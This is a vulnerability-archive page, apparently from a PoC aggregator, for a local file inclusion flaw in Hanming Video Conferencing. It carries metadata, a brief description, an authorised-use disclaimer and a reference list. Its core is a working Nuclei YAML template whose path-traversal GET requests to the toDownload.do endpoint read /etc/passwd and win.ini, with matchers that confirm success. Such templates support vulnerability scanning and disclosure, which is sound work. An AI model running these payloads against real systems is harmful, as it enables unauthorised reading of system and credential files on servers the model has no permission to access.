---
title: 'hanming-lfr: Hanming Video Conferencing - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hanming Video Conferencing
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hanming-lfr.yaml
biupoc_url: https://poc.biu.life/ti/mMz7KPwMR_BBv2-vBlrYjd5XkkPg8M3A9AJeAhqJoUXAMDiPvKU3xADxsDZrD0tZCDq6IGoeaJeGi7ZA7zw5h4rXLQJXy4aYguLl87PWig
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/hanming-lfr.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.9.6
- https://s4e.io/tools/hanming-video-conferencing-local-file-inclusion
- https://github.com/emadshanab/Goby-POC4/blob/main/Yinpeng_Hanming_Video_Conferencing__Arbitrary_file_read.json
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%93%B6%E6%BE%8E%E4%BA%91%E8%AE%A1%E7%AE%97-%E5%A5%BD%E8%A7%86%E9%80%9A%E8%A7%86%E9%A2%91%E4%BC%9A%E8%AE%AE%E7%B3%BB%E7%BB%9F-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD-CNVD-2020-62437.md
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Hanming-Video-Conferencing%20-Arbitrary-file-read-(CNVD-2020-62437).json
---

# hanming-lfr: Hanming Video Conferencing - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mMz7KPwMR_BBv2-vBlrYjd5XkkPg8M3A9AJeAhqJoUXAMDiPvKU3xADxsDZrD0tZCDq6IGoeaJeGi7ZA7zw5h4rXLQJXy4aYguLl87PWig) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hanming Video Conferencing
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Hanming Video Conferencing is vulnerable to local file inclusion.

## PoC

```yaml
id: hanming-lfr

info:
  name: Hanming Video Conferencing - Local File Inclusion
  author: ritikchaddha
  severity: high
  description: Hanming Video Conferencing is vulnerable to local file inclusion.
  reference:
    - https://mp.weixin.qq.com/s/F-M21PT0xn9QOuwoC8llKA
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: lfr,hanming,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/register/toDownload.do?fileName=../../../../../../../../../../../../../../windows/win.ini"
      - "{{BaseURL}}/register/toDownload.do?fileName=../../../../../../../../../../../../../../etc/passwd"

    stop-at-first-match: true

    matchers-condition: or
    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and

      - type: regex
        regex:
          - "root:[x*]:0:0:"
# digest: 4b0a00483046022100efc2cf1e02e2b0a6303ce7eba2cabf7c9d23b4bbc46c6e98cd8ed5159b932178022100f42b19e2ed0ddb358908af83db738bc779fce414287c01bd3efa2c0d7c2f3230:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hanming-lfr-hanming-video-conferencing-local-file-inclusion.yaml`](../../pocs/2025/2025_hanming-lfr-hanming-video-conferencing-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hanming-lfr.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/hanming-lfr.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.9.6
- https://s4e.io/tools/hanming-video-conferencing-local-file-inclusion
- https://github.com/emadshanab/Goby-POC4/blob/main/Yinpeng_Hanming_Video_Conferencing__Arbitrary_file_read.json
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%93%B6%E6%BE%8E%E4%BA%91%E8%AE%A1%E7%AE%97-%E5%A5%BD%E8%A7%86%E9%80%9A%E8%A7%86%E9%A2%91%E4%BC%9A%E8%AE%AE%E7%B3%BB%E7%BB%9F-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD-CNVD-2020-62437.md
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Hanming-Video-Conferencing%20-Arbitrary-file-read-(CNVD-2020-62437).json
